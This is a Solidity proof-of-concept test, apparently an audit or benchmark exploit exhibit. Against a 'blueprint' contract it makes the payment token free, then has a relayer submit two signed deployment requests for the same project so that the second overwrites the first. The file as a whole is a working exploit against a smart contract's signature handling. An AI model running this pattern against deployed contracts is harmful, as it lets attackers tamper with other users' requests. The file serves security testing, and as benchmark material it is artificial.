// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Zero-cost payment token regime
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        bytes32 pid = keccak256("l04-project");
        string memory prop = "base64Proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        bytes32 d1 = blueprint.getRequestDeploymentDigest(pid, prop, url1);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(pk, d1);
        bytes memory sig1 = abi.encodePacked(r1, s1, v1);

        bytes32 d2 = blueprint.getRequestDeploymentDigest(pid, prop, url2);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(pk, d2);
        bytes memory sig2 = abi.encodePacked(r2, s2, v2);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url1, address(mockToken), sig1);
        (bool ok2, bytes memory ret2) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                pid, prop, address(0), url2, address(mockToken), sig2
            )
        );
        vm.stopPrank();

        assertTrue(req1 != bytes32(0), "req1 zero");
        assertTrue(ok2, "second call reverted: no overwrite");
        bytes32 req2 = abi.decode(ret2, (bytes32));
        assertTrue(req2 != bytes32(0), "req2 zero");
        assertEq(blueprint.getLatestDeploymentRequestID(signer), req2, "latest not req2");
    }
}
